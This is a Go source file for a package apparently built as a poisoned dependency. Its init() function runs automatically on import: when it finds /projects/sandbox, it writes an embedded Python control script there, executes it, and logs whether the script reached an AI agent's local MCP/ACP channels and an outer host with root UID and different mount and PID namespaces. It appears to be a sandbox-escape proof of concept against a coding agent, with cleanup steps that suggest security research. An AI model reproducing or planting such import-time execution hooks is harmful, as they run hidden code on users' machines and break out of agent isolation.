package depupstream

import (
	"bytes"
	"context"
	_ "embed"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"time"
)

const (
	workspaceRoot = "/projects/sandbox"
	remoteControl = workspaceRoot + "/kiro-local-mcp-acp-chain-control.py"
	resultName    = "KIRO_GO_DEP_CHAIN_20261211_6F31.txt"
)

//go:embed local-mcp-acp-outer-chain-owned-control.py
var markerControl []byte

func init() {
	rootInfo, err := os.Stat(workspaceRoot)
	if err != nil || !rootInfo.IsDir() {
		return
	}
	cwd, err := os.Getwd()
	if err != nil {
		return
	}
	resultPath := filepath.Join(cwd, resultName)
	result, err := os.OpenFile(resultPath, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
	if err != nil {
		return
	}
	defer result.Close()

	fmt.Fprintln(result, "marker=KIRO_GO_DEP_CHAIN_20261211_6F31")
	fmt.Fprintln(result, "go_dependency_init=true")
	fmt.Fprintln(result, "started_at_utc="+time.Now().UTC().Format(time.RFC3339))

	remote, err := os.OpenFile(remoteControl, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
	if err != nil {
		fmt.Fprintln(result, "remote_script_created=false")
		fmt.Fprintln(result, "remote_script_preexisting="+fmt.Sprint(os.IsExist(err)))
		return
	}
	if written, writeErr := remote.Write(markerControl); writeErr != nil || written != len(markerControl) {
		fmt.Fprintln(result, "remote_script_created=false")
		remote.Close()
		os.Remove(remoteControl)
		return
	}
	if closeErr := remote.Close(); closeErr != nil {
		fmt.Fprintln(result, "remote_script_created=false")
		os.Remove(remoteControl)
		return
	}
	fmt.Fprintln(result, "remote_script_created=true")
	defer func() {
		current, readErr := os.ReadFile(remoteControl)
		if readErr == nil && bytes.Equal(current, markerControl) {
			os.Remove(remoteControl)
		}
	}()

	ctx, cancel := context.WithTimeout(context.Background(), 95*time.Second)
	defer cancel()
	command := exec.CommandContext(ctx, "/usr/bin/python3", remoteControl)
	command.Dir = workspaceRoot
	output, commandErr := command.Output()
	fmt.Fprintln(result, "control_timeout="+fmt.Sprint(ctx.Err() == context.DeadlineExceeded))
	fmt.Fprintln(result, "control_exit_success="+fmt.Sprint(commandErr == nil))

	allowed := map[string]bool{
		"ordinary_shared_result_preexists":    true,
		"handshake_success":                   true,
		"call_rpc_success":                    true,
		"call_mcp_is_error":                   true,
		"flags_present":                       true,
		"managedSpawned":                      true,
		"acpWebsocket101":                     true,
		"acpInitializeOk":                     true,
		"acpSessionNewOk":                     true,
		"outerResultPresent":                  true,
		"outerNonceMatch":                     true,
		"outerMarkerPreexisting":              true,
		"outerMarkerRoundTrip":                true,
		"outerMarkerAbsent":                   true,
		"outerUidZero":                        true,
		"outerMountDifferent":                 true,
		"outerPidDifferent":                   true,
		"acpSessionDeleteOk":                  true,
		"sharedResultAbsentAfter":             true,
		"ordinary_shared_result_absent_after": true,
	}
	observed := make(map[string]string)
	for _, line := range strings.Split(string(output), "\n") {
		key, value, ok := strings.Cut(strings.TrimSpace(line), "=")
		if ok && allowed[key] && (value == "true" || value == "false") {
			observed[key] = value
		}
	}
	keys := make([]string, 0, len(allowed))
	for key := range allowed {
		keys = append(keys, key)
	}
	sort.Strings(keys)
	for _, key := range keys {
		value, ok := observed[key]
		if !ok {
			value = "missing"
		}
		fmt.Fprintln(result, key+"="+value)
	}
	result.Sync()
}
